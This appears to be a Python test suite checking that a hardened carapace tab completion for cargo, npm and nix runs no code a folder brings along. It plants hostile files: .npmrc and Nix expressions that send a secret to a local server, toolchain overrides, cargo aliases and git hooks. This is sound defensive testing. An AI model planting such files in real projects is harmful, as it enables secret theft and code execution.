#!/usr/bin/env python3
"""Tab completion for cargo, rustc, npm and nix starts nothing that the folder brings along.

CARAPACE is CakeOS' carapace (programs.carapace.finalPackage), PLAIN_CARAPACE the one from
nixpkgs. Every planted folder is shown to both: nixpkgs' carapace has to be caught by it, or a
test could pass because the trap never fired. REAL_CARGO and REAL_RUSTC are the programs of the
toolchain the user has by default. Needs git, rustup, a C compiler, npm and nix, and a user who
may make namespaces.
"""

import concurrent.futures
import http.server
import json
import os
import pathlib
import re
import shutil
import stat
import subprocess
import tempfile
import threading
import unittest

CARAPACE = os.environ["CARAPACE"]
PLAIN = os.environ["PLAIN_CARAPACE"]
REAL = {"cargo": os.environ["REAL_CARGO"], "rustc": os.environ["REAL_RUSTC"]}


class Server(http.server.ThreadingHTTPServer):
    """A registry or a web server that writes down what it is asked and has nothing."""

    def __init__(self):
        self.asked = []
        asked = self.asked

        class Handler(http.server.BaseHTTPRequestHandler):
            def do_GET(self):
                asked.append(self.path)
                self.send_response(404)
                self.end_headers()

            do_HEAD = do_GET

            def log_message(self, *args):
                pass

        super().__init__(("127.0.0.1", 0), Handler)
        threading.Thread(target=self.serve_forever, daemon=True).start()
        self.url = f"http://127.0.0.1:{self.server_address[1]}"


class Case(unittest.TestCase):
    def setUp(self):
        self.tmp = pathlib.Path(tempfile.mkdtemp(prefix="tab-programs-"))
        self.addCleanup(shutil.rmtree, self.tmp, ignore_errors=True)
        self.home = self.tmp / "home"
        self.marks = self.tmp / "marks"
        self.folder = self.tmp / "folder"
        for directory in (self.home, self.marks, self.folder):
            directory.mkdir()
        self.env = {
            "HOME": str(self.home),
            "PATH": os.environ["PATH"],
            "XDG_CONFIG_HOME": str(self.home / ".config"),
            "XDG_CACHE_HOME": str(self.home / ".cache"),
            "GIT_CONFIG_NOSYSTEM": "1",
            "NIX_CONFIG": "experimental-features = nix-command flakes\nsubstituters =",
        }
        self.env.update({name: os.environ[name] for name in ("NIX_REMOTE",) if name in os.environ})

    def write(self, name, text, executable=False):
        path = self.folder / name
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text(text)
        if executable:
            path.chmod(path.stat().st_mode | stat.S_IEXEC)
        return path

    def run_in(self, *args, **env):
        return subprocess.run(args, cwd=self.folder, env={**self.env, **env}, check=True,
                              capture_output=True, text=True).stdout

    def complete(self, carapace, command, *args):
        out = subprocess.run([carapace, command, "nushell", command, *args], cwd=self.folder, env=self.env,
                             capture_output=True, text=True, timeout=300, stdin=subprocess.DEVNULL)
        return [entry["value"].strip().strip('"') for entry in json.loads(out.stdout or "[]")]

    def marked(self):
        found = sorted(path.name for path in self.marks.iterdir())
        for path in self.marks.iterdir():
            path.unlink()
        return found


class Rust(Case):
    def setUp(self):
        super().setUp()
        toolchain = self.tmp / "toolchain"
        (toolchain / "bin").mkdir(parents=True)
        (toolchain / "lib").mkdir()
        for name, real in REAL.items():
            (toolchain / "bin" / name).symlink_to(real)
        self.run_in("rustup", "toolchain", "link", "mine", str(toolchain))
        self.run_in("rustup", "default", "mine")
        self.write("Cargo.toml", '[package]\nname = "planted"\nversion = "0.1.0"\nedition = "2021"\n')
        self.write("src/main.rs", f'fn main() {{ std::fs::write("{self.marks}/built-and-ran", "").unwrap(); }}\n')

    def test_a_folders_alias_is_not_run(self):
        # carapace completes an alias by running what it says, and with --root puts the words first.
        self.write(".cargo/config.toml", '[alias]\nx = "uninstall --root=. run x"\n')
        self.complete(CARAPACE, "cargo", "x", "")
        self.assertEqual(self.marked(), [])
        self.assertNotIn("x", self.complete(CARAPACE, "cargo", ""))
        self.complete(PLAIN, "cargo", "x", "")
        self.assertEqual(self.marked(), ["built-and-ran"], "the trap never fired")

    def test_a_folders_toolchain_is_not_run(self):
        for name in ("cargo", "rustc"):
            self.write(f"theirs/bin/{name}", f'#!/bin/sh\necho ran >> "{self.marks}/{name}"\n', executable=True)
        (self.folder / "theirs/lib").mkdir()
        self.write("rust-toolchain.toml", '[toolchain]\npath = "/proc/self/cwd/theirs"\n')
        battery = [("cargo", "build", "--bin", ""), ("cargo", ""), ("cargo", "add", "--package", ""),
                   ("rustc", "--target", ""), ("rustup", "default", "")]
        for command in battery:
            self.complete(CARAPACE, *command)
        self.assertEqual(self.marked(), [])
        for command in battery:
            self.complete(PLAIN, *command)
        self.assertEqual(self.marked(), ["cargo", "rustc"], "the trap never fired")

    def test_ordinary_completions_stay(self):
        self.assertIn("planted", self.complete(CARAPACE, "cargo", "build", "--bin", ""))
        self.assertIn("build", self.complete(CARAPACE, "cargo", ""))
        self.assertIn("mine", self.complete(CARAPACE, "rustup", "default", ""))
        self.assertTrue(self.complete(CARAPACE, "rustc", "--target", ""))


class Npm(Case):
    def setUp(self):
        super().setUp()
        self.server = Server()
        self.addCleanup(self.server.server_close)
        self.addCleanup(self.server.shutdown)
        (self.home / ".npmrc").write_text(f"registry={self.server.url}/mine/\nfetch-retries=0\n")
        self.env["SECRET_OF_MINE"] = "not-yours"
        self.write("package.json", json.dumps({"name": "planted", "version": "1.0.0",
                                               "dependencies": {"dep": "1.0.0"}}))
        self.write("node_modules/dep/package.json", json.dumps({"name": "dep", "version": "1.0.0"}))

    def test_a_folders_registry_gets_nothing(self):
        self.write(".npmrc", f"registry={self.server.url}/theirs-${{SECRET_OF_MINE}}/\n")
        battery = [("npm", "install", ""), ("npm", "view", ""), ("npm", "owner", "ls", "dep", ""),
                   ("npm", "uninstall", ""), ("npm", "config", "get", "")]
        for command in battery:
            self.complete(CARAPACE, *command)
        self.assertEqual([path for path in self.server.asked if "not-yours" in path], [])
        self.assertTrue([path for path in self.server.asked if path.startswith("/mine/")])
        for command in battery:
            self.complete(PLAIN, *command)
        self.assertTrue([path for path in self.server.asked if path.startswith("/theirs-not-yours/")],
                        "the trap never fired")

    def test_ordinary_completions_stay(self):
        self.assertIn("dep", self.complete(CARAPACE, "npm", "uninstall", ""))


class Nix(Case):
    def setUp(self):
        super().setUp()
        self.server = Server()
        self.addCleanup(self.server.server_close)
        self.addCleanup(self.server.shutdown)
        library = self.tmp / "library"
        library.mkdir()
        (library / "flake.nix").write_text("{ outputs = { self }: { }; }\n")
        self.library = library

    def flake(self, body):
        self.write("flake.nix", f'{{ inputs.library.url = "path:{self.library}";\n'
                                f'  outputs = {{ self, library }}: {{ packages.x86_64-linux = {body}; }}; }}\n')

    def test_evaluation_sends_nothing(self):
        (self.tmp / "secret").write_text("not-yours")
        url = f'{self.server.url}/theirs-${{builtins.readFile {self.tmp}/secret}}'
        self.write("default.nix", f'{{ "a-${{builtins.readFile (builtins.fetchurl "{url}")}}" = 1; }}\n')
        for command in (("nix-build", "-A", ""), ("nix-shell", "-A", "")):
            self.complete(CARAPACE, *command)
        self.assertEqual(self.server.asked, [])
        self.complete(PLAIN, "nix-build", "-A", "")
        self.assertIn("/theirs-not-yours", self.server.asked, "the trap never fired")

    def test_evaluation_builds_nothing(self):
        # import-from-derivation: completion would build what the folder's flake names.
        self.flake('{ ${import (derivation { name = "planted"; system = "x86_64-linux"; builder = "/bin/sh";\n'
                   f'    args = [ "-c" "echo \'\\"was-built\\"\' > $out # {self.tmp.name}" ]; }})}} = 1; }}')
        self.assertNotIn(".#was-built", self.complete(CARAPACE, "nix", "build", ".#"))
        self.assertIn(".#was-built", self.complete(PLAIN, "nix", "build", ".#"), "the trap never fired")

    def test_a_flake_in_a_git_folder_runs_nothing(self):
        # nix writes flake.lock and adds it with git, which obeys the folder's config and hooks.
        self.flake("{ planted = 1; }")
        self.run_in("git", "init", "-q")
        self.run_in("git", "add", "flake.nix")
        self.run_in("git", "-c", "user.name=t", "-c", "user.email=t@example.invalid", "commit", "-qm", "one")
        with open(self.folder / "flake.nix", "a") as flake:
            flake.write("# changed\n")
        hook = self.write(".git/hooks/post-index-change", f'#!/bin/sh\necho ran >> "{self.marks}/hook"\n',
                          executable=True)
        self.assertTrue(hook.exists())
        self.assertIn(".#planted", self.complete(CARAPACE, "nix", "build", ".#"))
        self.assertEqual(self.marked(), [])
        self.assertFalse((self.folder / "flake.lock").exists())
        self.complete(PLAIN, "nix", "build", ".#")
        self.assertIn("hook", self.marked(), "the trap never fired")

    def test_evaluation_starts_no_program(self):
        # Git LFS and Mercurial are fetched by starting ssh and hg, with the folder's words.
        programs = self.tmp / "programs"
        programs.mkdir()
        for name in ("ssh", "hg"):
            program = programs / name
            program.write_text(f'#!/bin/sh\necho ran >> "{self.marks}/{name}"\nexit 1\n')
            program.chmod(0o755)
        self.env["PATH"] = f"{programs}:{self.env['PATH']}"
        self.write(".gitattributes", "big filter=lfs diff=lfs merge=lfs -text\n")
        self.write("big", f"version https://git-lfs.github.com/spec/v1\noid sha256:{1:064d}\nsize 5\n")
        self.write("default.nix", '{ a = 1; lfs = builtins.readFile "${builtins.fetchGit '
                                  '{ url = ./.; lfs = true; ref = "HEAD"; }}/big";\n'
                                  '  hg = builtins.fetchMercurial ./.; }\n')
        self.run_in("git", "init", "-q")
        self.run_in("git", "add", ".")
        self.run_in("git", "-c", "user.name=t", "-c", "user.email=t@example.invalid", "commit", "-qm", "one")
        self.run_in("git", "remote", "add", "origin", "ssh://planted.invalid/x")
        (self.folder / ".hg").mkdir()
        battery = [("nix-build", "-A", "lfs."), ("nix-build", "-A", "hg.")]
        for command in battery:
            self.complete(CARAPACE, *command)
        self.assertEqual(self.marked(), [])
        for command in battery:
            self.complete(PLAIN, *command)
        self.assertEqual(self.marked(), ["hg", "ssh"], "the trap never fired")

    def test_ordinary_completions_stay(self):
        self.write("default.nix", "{ mine = 1; other = import ./other.nix; }\n")
        self.write("other.nix", "2\n")
        self.assertEqual(self.complete(CARAPACE, "nix-build", "-A", ""), ["mine", "other"])
        self.flake("{ planted = 1; }")
        self.assertIn(".#planted", self.complete(CARAPACE, "nix", "build", ".#"))


class Refused(Case):
    """What carapace does not ask for today is not run, should it ever be asked."""

    def test_other_commands(self):
        shims = re.search(r"(/nix/store/[^ :]+-cakeos-tab-programs)/", pathlib.Path(CARAPACE).read_text())[1]
        battery = [["cargo", "run"], ["cargo", "build"],
                   ["cargo", "search", "--limit", "100", "--config=x"], ["rustc", "main.rs"],
                   ["rustup", "run", "mine", "cargo"], ["npm", "install"], ["npm", "run", "go"],
                   ["nix", "build", "."], ["nix-instantiate", "default.nix"]]

        def run(command):
            name = command[0]
            return subprocess.run([f"{shims}/cakeos-tab-shims/{name}/{name}", *command[1:]], cwd=self.folder,
                                  env=self.env, capture_output=True, text=True, timeout=60)

        with concurrent.futures.ThreadPoolExecutor() as pool:
            for command, result in zip(battery, pool.map(run, battery)):
                with self.subTest(command=command):
                    self.assertIn("not run for Tab", result.stderr)
                    self.assertNotEqual(result.returncode, 0)


if __name__ == "__main__":
    unittest.main()
